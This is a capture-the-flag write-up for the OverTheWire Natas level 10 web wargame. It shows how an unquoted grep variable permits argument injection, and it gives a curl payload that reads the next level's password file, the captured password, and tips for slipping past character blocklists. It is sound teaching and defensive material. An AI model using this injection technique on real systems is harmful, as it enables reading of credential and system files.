# OverTheWire Natas — Level 10

**Platform:** OverTheWire Natas (free web wargame — no account, no payment)
**Lab type:** Web security / command injection filter bypass (grep file argument)
**Difficulty:** Beginner
**Solved:** 9 December 2026
**Connection:** `http://natas10.natas.labs.overthewire.org/` (password from Level 9)

## Objective

Find the password for natas11. Same word search as Level 9, but now "we filter on certain characters" — `;`, `&` and `|` are blocked.

## Solution

1. Log in as `natas10` (password from Level 9). The page filters `;`, `&`, `|` — but the underlying command is unquoted:
   ```
   grep -i $needle dictionary.txt
   ```
   Because `$needle` is not quoted, extra words in the input become extra *arguments* to grep — including filenames.
2. Pass a pattern plus the password file as an extra argument. The pattern must match a line in the password file (a single 32-character line), so use a letter class:
   ```
   curl -u natas10:<password> --data-urlencode "needle=[a-z] /etc/natas_webpass/natas11" -d "submit=1" http://natas10.natas.labs.overthewire.org/
   ```
   The shell runs `grep -i [a-z] /etc/natas_webpass/natas11 dictionary.txt`, and grep prints the matching line with its filename:
   ```
   /etc/natas_webpass/natas11:VUMQDmuITOEHzhviLE5V0VG9cPMQkyxd
   ```
   (A first attempt with pattern `a` printed only dictionary matches — the password has no `a`; the `[a-z]` class matches any letter.)

## Result

Password for natas11: `VUMQDmuITOEHzhviLE5V0VG9cPMQkyxd` — verified by logging in as natas11 (HTTP 200).

## Practical Explanation

- **Unquoted variables are argument injection:** even without `;` or `|`, a space in the input adds new arguments. Here the new argument was a filename, and grep happily searched it.
- **Filters that block a few characters rarely block the vulnerability:** the dangerous feature (shell word-splitting) was still there.

## Lessons Learned

- When `;|&` are blocked, look for argument injection: spaces, `-` options (`-e`, `-f`), and extra filenames.
- If a guessed pattern fails, the pattern may simply not match the target — use a character class that covers the whole alphabet.

## Mitigation

- Quote every shell variable (`"$needle"`) and escape arguments — better, do not call the shell at all.
- Blocklists of "dangerous characters" are not a fix; the design (shell + user input) is the flaw.
